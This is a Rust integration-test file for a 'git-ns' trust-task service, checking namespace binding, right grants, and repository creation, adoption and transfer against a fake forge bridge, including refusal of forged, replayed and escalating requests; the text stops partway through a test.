//! End-to-end tests of the `git-ns/*` family through the dispatch spine:
//! signed documents in, the specification's codes and records out.
//!
//! Test names cite what they hold — the fixed rule, or the task's numbered
//! *Request* step.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use serde_json::{Value, json};
use trust_tasks_rs::TrustTask;
use vti_rooms_dtg::test_support::Party;
use vti_specs::git_ns::bridge::job::v0_8 as job_wire;
use vti_specs::git_ns::namespace::reseat::v0_5 as reseat3;

use crate::acl::{VtcAclEntry, VtcRole, store_acl_entry};
use crate::registry::MockRegistryClient;
use crate::server::AppState;
use crate::test_support::{TEST_VTC_DID, TestVtc};
use crate::trust_tasks::{JoinAuthCtx, TrustTaskOutcome, dispatch_trust_task_core};

use super::GitNsConfig;
use super::bridge::{BridgeClient, BridgeSendError};
use super::model::{RepoState, Scope};
use super::projection::{self, Backoff};
use super::store::{self, Snapshot};

const URI: &str = "https://trusttasks.org/spec/git-ns";
/// `git-ns/namespace/reseat/0.5`, the current reseat version.
const RESEAT_URI: &str = <reseat3::Payload as trust_tasks_rs::Payload>::TYPE_URI;

/// The current version of each task, the one these tests send. The versions
/// trust-tasks-tf #1544 superseded are served beside it
/// (`superseded_versions_are_still_answered`).
fn uri(task: &str) -> String {
    let version = match task {
        "namespace/bind" | "bridge/result" | "roles/reproject" => "0.2",
        "namespace/list" | "repo/list" | "account/list" | "right/break-glass" | "right/ratify" => {
            "0.3"
        }
        "repo/adopt"
        | "repo/transfer"
        | "repo/archive"
        | "right/list"
        | "right/issued-by-departed"
        | "projection/show"
        | "activity/list" => "0.4",
        "right/grant" | "right/revoke" | "repo/create" | "drift/resolve" | "namespace/reseat"
        | "bridge/job/list" => "0.5",
        "bridge/event" => "0.6",
        "view" => "0.7",
        "bridge/job" => "0.8",
        _ => "0.1",
    };
    format!("{URI}/{task}/{version}")
}

/// The `did:key` of an ML-DSA-87 key: 3,552 characters, more than the 2,048
/// every `git-ns` DID admitted before `git-ns/_shared/0.7` (trust-tasks-tf
/// #1541, #1544) and within the 4,096 it admits.
pub(crate) fn ml_dsa_87_did_key() -> String {
    use vta_signing::Signer as _;
    let key =
        vta_signing::SigningSecret::ml_dsa_from_seed(vta_signing::Algorithm::MlDsa87, &[7; 32])
            .unwrap();
    let did = key.public_key().to_did_key();
    assert!(did.len() > 2048 && did.len() <= 4096, "{}", did.len());
    did
}

#[test]
fn reseat_0_3_requires_a_proof_and_a_did_core_subject() {
    const { assert!(<reseat3::Payload as trust_tasks_rs::Payload>::IS_PROOF_REQUIRED) };
    let p: reseat3::Payload = serde_json::from_value(json!({
        "namespace": "ns_1", "subject": "did:key:z6Mkcarol", "statement": "why"
    }))
    .unwrap();
    assert_eq!(p.subject.to_string(), "did:key:z6Mkcarol");
    assert!(
        serde_json::from_value::<reseat3::Payload>(json!({
            "namespace": "ns_1", "subject": "did:key:z6Mk#frag", "statement": "why"
        }))
        .is_err()
    );
}

/// A bridge that accepts every job and remembers them.
#[derive(Default)]
struct FakeBridge {
    jobs: Mutex<Vec<(String, Value)>>,
    /// When set, the bridge reports each job's result *while* its send is
    /// still in flight — the race the dispatcher's write-back must survive.
    race: Mutex<Option<vti_common::store::KeyspaceHandle>>,
    /// When set, the bridge predates `git-ns/bridge/job` 0.4: it answers
    /// `trust-task-discovery` with `unsupportedType`, as a bridge that
    /// handles only jobs does, and refuses a 0.4 job the same way.
    pre_v0_4: Mutex<bool>,
    /// The type URI each job in `jobs` was sent as.
    types: Mutex<Vec<String>>,
    /// Discovery requests answered.
    discoveries: Mutex<u32>,
    /// When set, the bridge predates `git-ns/bridge/job` 0.7 (`vgi-bridge`
    /// before v0.31.0): it lists 0.6 only, and refuses 0.7.
    pre_v0_7: Mutex<bool>,
}

#[async_trait]
impl BridgeClient for FakeBridge {
    async fn discover_jobs(
        &self,
        _bridge_did: &str,
        _timeout: Duration,
    ) -> Result<Vec<String>, BridgeSendError> {
        *self.discoveries.lock().unwrap() += 1;
        if *self.pre_v0_4.lock().unwrap() {
            return Err(BridgeSendError::Rejected {
                code: "unsupportedType".into(),
                message: "this bridge handles git-ns/bridge/job only".into(),
            });
        }
        if *self.pre_v0_7.lock().unwrap() {
            return Ok(vec![format!("{URI}/bridge/job/0.6")]);
        }
        Ok(vec![super::bridge::JOB_TYPE.to_string()])
    }

    async fn send_job(
        &self,
        bridge_did: &str,
        type_uri: &str,
        payload: &Value,
        _timeout: Duration,
    ) -> Result<job_wire::Response, BridgeSendError> {
        if *self.pre_v0_4.lock().unwrap() {
            return Err(BridgeSendError::Rejected {
                code: "unsupportedType".into(),
                message: "this bridge handles git-ns/bridge/job 0.1 and 0.2".into(),
            });
        }
        if *self.pre_v0_7.lock().unwrap() {
            return Err(BridgeSendError::Rejected {
                code: "unsupportedVersion".into(),
                message: "this bridge handles git-ns/bridge/job 0.6".into(),
            });
        }
        self.jobs
            .lock()
            .unwrap()
            .push((bridge_did.to_string(), payload.clone()));
        self.types.lock().unwrap().push(type_uri.to_string());
        let racing = self.race.lock().unwrap().clone();
        if let Some(ks) = racing
            && let Some(id) = payload["jobId"].as_str()
            && let Some(mut job) = super::bridge::get_job(&ks, id).await.unwrap()
        {
            job.state = super::bridge::JobState::Succeeded;
            job.result = Some(json!({ "jobId": id, "outcome": "succeeded" }));
            super::bridge::put_job(&ks, &job).await.unwrap();
        }
        let mut ack = json!({ "jobId": payload["jobId"], "accepted": true });
        if matches!(
            payload["kind"].as_str(),
            Some("beginBind" | "beginAccountLink")
        ) {
            ack["next"] = json!({
                "url": "https://github.com/apps/acme-vgi/installations/new?state=nonce",
                "expiresAt": "2099-01-01T00:00:00Z",
            });
        }
        Ok(serde_json::from_value(ack).unwrap())
    }
}

struct Fixture {
    vtc: TestVtc,
    bridge: Arc<FakeBridge>,
    admin: Party,
    bob: Party,
    carol: Party,
    stranger: Party,
    bridge_party: Party,
}

/// [`crate::test_support::seed_acl`], and the member record a git right
/// needs beside the entry.
async fn seed_acl(state: &AppState, did: &str, role: VtcRole) {
    crate::test_support::seed_acl(&state.acl_ks, did, role).await;
    crate::members::store_member(&state.members_ks, &crate::members::Member::fresh(did))
        .await
        .unwrap();
}

async fn fixture_with(config: GitNsConfig) -> Fixture {
    let bridge = Arc::new(FakeBridge::default());
    let bridge_party = Party::new();
    let mut config = config;
    config
        .bridges
        .insert("github.com".into(), bridge_party.did.clone());
    let vtc = TestVtc::builder()
        .with_audit(true)
        .with_signers(true)
        .with_git_ns_bridge(bridge.clone())
        .with_git_ns_config(config)
        .build()
        .await;
    crate::policy::default::install_defaults(&vtc.state.policies_ks, &vtc.state.active_policies_ks)
        .await
        .unwrap();
    let f = Fixture {
        vtc,
        bridge,
        admin: Party::new(),
        bob: Party::new(),
        carol: Party::new(),
        stranger: Party::new(),
        bridge_party,
    };
    seed_acl(&f.vtc.state, &f.admin.did, VtcRole::Admin).await;
    seed_acl(&f.vtc.state, &f.bob.did, VtcRole::Member).await;
    seed_acl(&f.vtc.state, &f.carol.did, VtcRole::Member).await;
    f
}

async fn fixture() -> Fixture {
    fixture_with(GitNsConfig::default()).await
}

async fn send(state: &AppState, who: &Party, task: &str, payload: Value) -> TrustTaskOutcome {
    let mut doc: TrustTask<Value> =
        vta_sdk::trust_task_sign::build_unsigned(&uri(task), payload, &who.did, TEST_VTC_DID)
            .unwrap();
    let key =
        vta_sdk::trust_task_sign::HolderKey::from_did_key(&who.did, &who.secret_multibase).unwrap();
    vta_sdk::trust_task_sign::sign_in_place_with(&mut doc, &key)
        .await
        .unwrap();
    let body = serde_json::to_vec(&doc).unwrap();
    dispatch_trust_task_core(state, &JoinAuthCtx::rest(), &body).await
}

/// The document a direct `right_grant_via` in these tests stands for: none
/// carries a single-administrator waiver, so it is never bound to.
fn test_waived_op() -> super::single_admin::WaivedOp<'static> {
    static PAYLOAD: std::sync::OnceLock<Value> = std::sync::OnceLock::new();
    super::single_admin::WaivedOp {
        type_uri: "https://trusttasks.org/spec/git-ns/drift/resolve/0.3",
        payload: PAYLOAD.get_or_init(|| json!({})),
        kind: "drift.adopt",
    }
}

fn payload(out: &TrustTaskOutcome) -> Value {
    let doc: Value = serde_json::from_slice(&out.body).unwrap();
    doc["payload"].clone()
}

fn message(out: &TrustTaskOutcome) -> String {
    payload(out)["message"]
        .as_str()
        .unwrap_or_default()
        .to_string()
}

fn code(out: &TrustTaskOutcome) -> String {
    let p = payload(out);
    assert!(
        p.get("code").is_some(),
        "expected an error, got {}",
        String::from_utf8_lossy(&out.body)
    );
    p["code"].as_str().unwrap().to_string()
}

fn ok(out: &TrustTaskOutcome) -> Value {
    assert!(
        out.status.is_success() && payload(out).get("code").is_none(),
        "expected success, got {} {}",
        out.status,
        String::from_utf8_lossy(&out.body)
    );
    payload(out)
}

/// Bind `github.com/acme` in manual mode as the admin; returns its id.
async fn bind_manual(f: &Fixture) -> String {
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "manual" }),
    )
    .await;
    ok(&out)["namespace"]["id"].as_str().unwrap().to_string()
}

async fn grant(
    f: &Fixture,
    actor: &Party,
    subject: &str,
    right: &str,
    resource: &str,
) -> TrustTaskOutcome {
    send(
        &f.vtc.state,
        actor,
        "right/grant",
        json!({ "subject": subject, "right": right, "resource": resource }),
    )
    .await
}

// ── namespace/bind, unbind ──────────────────────────────────────────────────

#[tokio::test]
async fn bind_manual_is_bound_at_once_and_the_binder_is_its_admin() {
    let f = fixture().await;
    let id = bind_manual(&f).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.namespace(&id).unwrap();
    assert_eq!(ns.state, super::model::NamespaceState::Bound);
    assert_eq!(
        super::rules::admins(&snap, &id, super::ops::now()),
        vec![f.admin.did.clone()]
    );
}

#[tokio::test]
async fn bind_item_1_needs_the_community_administrator_capability() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.bob,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "manual" }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

#[tokio::test]
async fn bind_item_2_refuses_an_owner_already_bound() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "manual" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/namespace/bind:alreadyBound");
}

#[tokio::test]
async fn bind_item_4_refuses_bridge_mode_with_no_bridge_for_the_forge() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "codeberg.org", "owner": "acme", "mode": "bridge" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/namespace/bind:noBridge");
}

#[tokio::test]
async fn bind_bridge_is_pending_until_the_bridge_reports_the_proof() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await;
    let body = ok(&out);
    assert_eq!(body["namespace"]["state"], "pending");
    assert!(
        body["next"]["url"]
            .as_str()
            .unwrap()
            .contains("state=nonce")
    );
    let ns_id = body["namespace"]["id"].as_str().unwrap().to_string();
    let job_id = f.bridge.jobs.lock().unwrap()[0].1["jobId"]
        .as_str()
        .unwrap()
        .to_string();

    // Nothing is granted in a pending namespace.
    let refused = grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&refused), "git-ns:namespaceNotBound");

    // Only the serving bridge may complete it.
    let event = json!({
        "namespace": ns_id,
        "event": { "type": "bindCompleted", "jobId": job_id, "ownerId": "91827364", "kind": "organization" },
    });
    let forged = send(&f.vtc.state, &f.stranger, "bridge/event", event.clone()).await;
    assert_eq!(code(&forged), "permissionDenied");

    ok(&send(&f.vtc.state, &f.bridge_party, "bridge/event", event.clone()).await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.namespace(&ns_id).unwrap();
    assert_eq!(ns.state, super::model::NamespaceState::Bound);
    assert_eq!(ns.owner_id.as_deref(), Some("91827364"));
    assert_eq!(
        super::rules::admins(&snap, &ns_id, super::ops::now()),
        vec![f.admin.did.clone()],
        "the administrator who asked receives git.ns.admin"
    );

    // A replayed completion finds no pending binding.
    let again = send(&f.vtc.state, &f.bridge_party, "bridge/event", event).await;
    assert_eq!(code(&again), "permissionDenied");
}

#[tokio::test]
async fn an_event_for_an_unknown_namespace_is_refused() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": "ns_nope", "event": { "type": "installationRemoved" } }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownNamespace");
}

/// `git-ns/bridge/event/0.6`, *Orphaned namespaces*, VTC step 1: a bridge
/// stops acting in a namespace on `git-ns:unknownNamespace`, so a namespace
/// whose record the VTC cannot read is answered `unavailable`, never as
/// unknown.
#[tokio::test]
async fn an_event_for_a_namespace_whose_record_is_unreadable_is_unavailable() {
    let f = fixture().await;
    f.vtc
        .state
        .git_ns
        .ks
        .insert_raw("ns:ns_garbled".as_bytes().to_vec(), b"not json".to_vec())
        .await
        .unwrap();
    let out = send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": "ns_garbled", "event": { "type": "installationRemoved" } }),
    )
    .await;
    assert_eq!(code(&out), "unavailable");

    // A namespace the VTC positively does not have is still unknown.
    let out = send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": "ns_nope", "event": { "type": "installationRemoved" } }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownNamespace");
}

/// `git-ns/bridge/event/0.6`: `bindCompleted` may carry `supersedes`. The VTC
/// records it in the namespace's audit history and restores nothing from it.
#[tokio::test]
async fn bind_completed_records_supersedes_in_the_audit_history_and_restores_nothing() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await;
    let ns_id = ok(&out)["namespace"]["id"].as_str().unwrap().to_string();
    let job_id = f.bridge.jobs.lock().unwrap()[0].1["jobId"]
        .as_str()
        .unwrap()
        .to_string();
    let event = json!({
        "namespace": ns_id,
        "event": {
            "type": "bindCompleted", "jobId": job_id, "ownerId": "91827364",
            "kind": "organization", "supersedes": ["ns_old_1", "ns_old_2"],
        },
    });
    ok(&send(&f.vtc.state, &f.bridge_party, "bridge/event", event).await);

    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(
        snap.namespace(&ns_id).unwrap().state,
        super::model::NamespaceState::Bound
    );
    // Nothing is restored: no namespace by a superseded id exists.
    assert!(snap.namespace("ns_old_1").is_none());
    assert!(snap.namespace("ns_old_2").is_none());
    assert_eq!(snap.namespaces.len(), 1);

    let mut rows = Vec::new();
    for (_, v) in f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
    {
        let Ok(env) = serde_json::from_slice::<vtc_audit::AuditEnvelope>(&v) else {
            continue;
        };
        if let vtc_audit::AuditEvent::GitNsOperation(d) = env.event
            && d.action == "gitNs.namespace.superseded"
        {
            rows.push(d);
        }
    }
    assert_eq!(rows.len(), 1, "one supersedes record");
    let d = &rows[0];
    assert_eq!(d.namespace.as_deref(), Some(ns_id.as_str()));
    let detail: Value = serde_json::from_str(d.detail.as_deref().unwrap()).unwrap();
    assert_eq!(detail, json!({ "supersedes": ["ns_old_1", "ns_old_2"] }));
}

/// A `bindCompleted` without `supersedes` records no supersedes entry.
#[tokio::test]
async fn bind_completed_without_supersedes_records_none() {
    let f = fixture().await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await;
    let ns_id = ok(&out)["namespace"]["id"].as_str().unwrap().to_string();
    let job_id = f.bridge.jobs.lock().unwrap()[0].1["jobId"]
        .as_str()
        .unwrap()
        .to_string();
    let event = json!({
        "namespace": ns_id,
        "event": { "type": "bindCompleted", "jobId": job_id, "ownerId": "1", "kind": "user" },
    });
    ok(&send(&f.vtc.state, &f.bridge_party, "bridge/event", event).await);
    for (_, v) in f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
    {
        let Ok(env) = serde_json::from_slice::<vtc_audit::AuditEnvelope>(&v) else {
            continue;
        };
        if let vtc_audit::AuditEvent::GitNsOperation(d) = env.event {
            assert_ne!(d.action, "gitNs.namespace.superseded");
        }
    }
}

/// The bind job goes out as `git-ns/bridge/job/0.8` to a bridge that lists it.
#[tokio::test]
async fn the_bind_job_goes_out_as_job_0_8() {
    let f = fixture().await;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    assert_eq!(
        f.bridge.types.lock().unwrap().as_slice(),
        ["https://trusttasks.org/spec/git-ns/bridge/job/0.8"]
    );
}

#[tokio::test]
async fn unbind_revokes_everything_and_detaches_every_repository() {
    let f = fixture_with(GitNsConfig {
        elevated_requires_admin: false,
        ..GitNsConfig::default()
    })
    .await;
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await);
    let out = send(
        &f.vtc.state,
        &f.admin,
        "namespace/unbind",
        json!({ "namespace": ns }),
    )
    .await;
    let body = ok(&out);
    assert_eq!(body["rightsRevoked"], 3, "ns.admin, repo.create, own");
    assert_eq!(body["reposDetached"], 1);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(snap.namespace(&ns).is_none());
    assert!(snap.rights.is_empty());
    assert!(snap.repos.iter().all(|r| r.state == RepoState::Detached));
}

// ── right/grant: the fixed rules ────────────────────────────────────────────

#[tokio::test]
async fn grant_rule_1_a_repository_right_on_a_namespace_is_a_scope_violation() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = grant(&f, &f.admin, &f.bob.did, "git.repo.own", "github.com/acme").await;
    assert_eq!(code(&out), "git-ns:scopeViolation");
}

#[tokio::test]
async fn grant_rule_2_repo_create_is_not_re_delegable() {
    let f = fixture().await;
    bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    let out = grant(
        &f,
        &f.bob,
        &f.carol.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "git-ns:escalation");
}

#[tokio::test]
async fn grant_rule_2_nothing_held_is_permission_denied() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = grant(
        &f,
        &f.bob,
        &f.carol.did,
        "git.commit.sign",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

#[tokio::test]
async fn grant_rule_5_namespace_rights_go_to_members_only() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = grant(
        &f,
        &f.admin,
        &f.stranger.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "git-ns:membersOnly");
}

#[tokio::test]
async fn grant_rule_6_the_default_policy_refuses_external_signers() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = grant(
        &f,
        &f.admin,
        &f.stranger.did,
        "git.commit.sign",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "git-ns:policyDenied");
}

#[tokio::test]
async fn grant_item_2_a_resource_in_no_namespace_is_unknown() {
    let f = fixture().await;
    let out = grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.commit.sign",
        "codeberg.org/acme",
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownNamespace");
}

#[tokio::test]
async fn grant_item_3_an_unrecorded_repository_is_unknown() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.commit.sign",
        "github.com/acme/nope",
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownRepo");
}

#[tokio::test]
async fn grant_item_5_an_expiry_in_the_past_is_refused() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({
            "subject": f.bob.did, "right": "git.commit.sign", "resource": "github.com/acme",
            "expiresAt": "2020-01-01T00:00:00Z",
        }),
    )
    .await;
    assert_eq!(code(&out), "git-ns/right/grant:expiryInPast");
}

#[tokio::test]
async fn grant_item_6_a_repeated_grant_returns_the_record_unchanged() {
    let f = fixture().await;
    bind_manual(&f).await;
    let first = ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.bob.did, "right": "git.commit.sign", "resource": "github.com/acme", "reason": "first" }),
    )
    .await);
    let second = ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.bob.did, "right": "git.commit.sign", "resource": "github.com/acme", "reason": "second" }),
    )
    .await);
    assert_eq!(first["right"], second["right"]);
    assert_eq!(second["right"]["reason"], "first");
}

#[tokio::test]
async fn elevated_actions_fall_back_to_community_administrators() {
    // Design §6: `own` is elevated. With no member step-up, the default
    // configuration admits it only from a community administrator.
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await);
    // Bob owns gadgets and the rights model lets him name a co-owner …
    let out = grant(
        &f,
        &f.bob,
        &f.carol.did,
        "git.repo.own",
        "github.com/acme/gadgets",
    )
    .await;
    // … but the consent fallback does not.
    assert_eq!(code(&out), "permissionDenied");
    // A normal-class grant goes through.
    ok(&grant(
        &f,
        &f.bob,
        &f.carol.did,
        "git.commit.sign",
        "github.com/acme/gadgets",
    )
    .await);
}

// ── repo/create, adopt, transfer, archive ───────────────────────────────────

#[tokio::test]
async fn create_in_a_manual_namespace_reserves_and_returns_manual_steps() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    let out = send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await;
    let body = ok(&out);
    assert_eq!(body["repo"]["state"], "pendingCreate");
    assert_eq!(body["repo"]["owners"], json!([f.bob.did]));
    let steps = body["manualSteps"].as_array().unwrap();
    assert!(
        steps
            .last()
            .unwrap()
            .as_str()
            .unwrap()
            .contains("cnm git adopt")
    );

    let again = send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await;
    assert_eq!(code(&again), "git-ns/repo/create:nameTaken");

    // A reservation publishes nothing.
    let view = projection::ProjectionView::load(&f.vtc.state)
        .await
        .unwrap();
    let want = projection::desired(&view, super::ops::now());
    assert!(want.keys().all(|k| !k.contains("gadgets")));
}

#[tokio::test]
async fn create_needs_repo_create() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    let out = send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

/// `git-ns/repo/create/0.3`: a `git.repo.create` implied by `git.ns.admin`
/// carries no creator ownership. The binder of `acme` (its namespace admin)
/// creating without naming an owner would own the repository on their own
/// authority: refused, nothing reserved.
#[tokio::test]
async fn create_on_an_implied_repo_create_refuses_the_creator_as_owner() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    for body in [
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public", "owners": [f.admin.did, f.bob.did] }),
    ] {
        let out = send(&f.vtc.state, &f.admin, "repo/create", body).await;
        assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
        assert!(
            payload(&out)["message"]
                .as_str()
                .unwrap()
                .contains("break-glass")
        );
    }
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        snap.repo_at("github.com/acme/gadgets").is_none(),
        "nothing reserved"
    );
}

/// … and naming another member as owner works: the namespace admin may
/// grant `own`, so the create records it for Bob, granted by the admin.
#[tokio::test]
async fn create_on_an_implied_repo_create_may_name_another_owner() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public", "owners": [f.bob.did] }),
    )
    .await);
    assert_eq!(body["repo"]["owners"], json!([f.bob.did]));
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at("github.com/acme/gadgets").unwrap();
    let rows = snap.rows(&Scope::Repo(repo.id.clone()));
    assert!(rows.iter().any(|r| r.subject == f.bob.did
        && r.right == super::model::Right::RepoOwn
        && r.granted_by == f.admin.did));
    assert!(!rows.iter().any(|r| r.subject == f.admin.did));
    // An owner who is not a member is refused (fixed rule 5).
    let stranger = Party::new();
    let out = send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": ns, "name": "sprockets", "visibility": "public", "owners": [stranger.did] }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:membersOnly");
}

/// An explicit `git.repo.create`, granted by someone else, keeps creator
/// ownership; a holder who cannot grant `own` names nobody else.
#[tokio::test]
async fn create_on_an_explicit_repo_create_makes_the_creator_owner() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await);
    assert_eq!(body["repo"]["owners"], json!([f.bob.did]));
    let out = send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "sprockets", "visibility": "public", "owners": [f.carol.did] }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:escalation");
}

/// A single-admin community breaks the glass once for `git.repo.create`;
/// what the admin creates on that record is theirs.
#[tokio::test]
async fn break_glass_repo_create_then_create_makes_the_creator_owner() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    ok(&break_glass(&f, &f.admin, "git.repo.create", "github.com/acme").await);
    for name in ["gadgets", "sprockets"] {
        let body = ok(&send(
            &f.vtc.state,
            &f.admin,
            "repo/create",
            json!({ "namespace": ns, "name": name, "visibility": "public" }),
        )
        .await);
        assert_eq!(body["repo"]["owners"], json!([f.admin.did]), "{name}");
    }
}

/// Fixed rule 5 of `git-ns/right/grant/0.3`: an elevated right goes only to a
/// member with an ACL entry — a fresh `did:key` the actor controls is refused
/// — and `maintain` and `commit.sign` stay policy's to decide.
#[tokio::test]
async fn elevated_rights_go_only_to_members() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let sock_puppet = Party::new();
    for (right, on) in [
        ("git.repo.own", res.as_str()),
        ("git.repo.create", "github.com/acme"),
        ("git.ns.admin", "github.com/acme"),
    ] {
        let out = grant(&f, &f.admin, &sock_puppet.did, right, on).await;
        assert_eq!(code(&out), "git-ns:membersOnly", "{right}");
    }
    let out = send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": res, "to": sock_puppet.did }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:membersOnly");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/gadgets", "owners": [sock_puppet.did] }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:membersOnly");
}

#[tokio::test]
async fn adopt_activates_a_reservation_and_refuses_a_managed_repository() {
    let f = fixture_with(GitNsConfig {
        elevated_requires_admin: false,
        ..GitNsConfig::default()
    })
    .await;
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await);
    // The reservation's owner finishes the job.
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/adopt",
        json!({ "resource": "github.com/acme/gadgets", "owners": [f.carol.did] }),
    )
    .await);
    assert_eq!(body["repo"]["state"], "active");
    let owners = body["repo"]["owners"].as_array().unwrap();
    assert_eq!(owners.len(), 2, "existing owners are kept and these added");

    let again = send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/gadgets", "owners": [f.carol.did] }),
    )
    .await;
    assert_eq!(code(&again), "git-ns/repo/adopt:alreadyManaged");
}

async fn active_repo(f: &Fixture) -> String {
    let ns = bind_manual(f).await;
    let _ = ns;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/widgets", "owners": [f.bob.did] }),
    )
    .await);
    "github.com/acme/widgets".into()
}

#[tokio::test]
async fn transfer_moves_ownership_in_one_change() {
    let f = fixture_with(GitNsConfig {
        elevated_requires_admin: false,
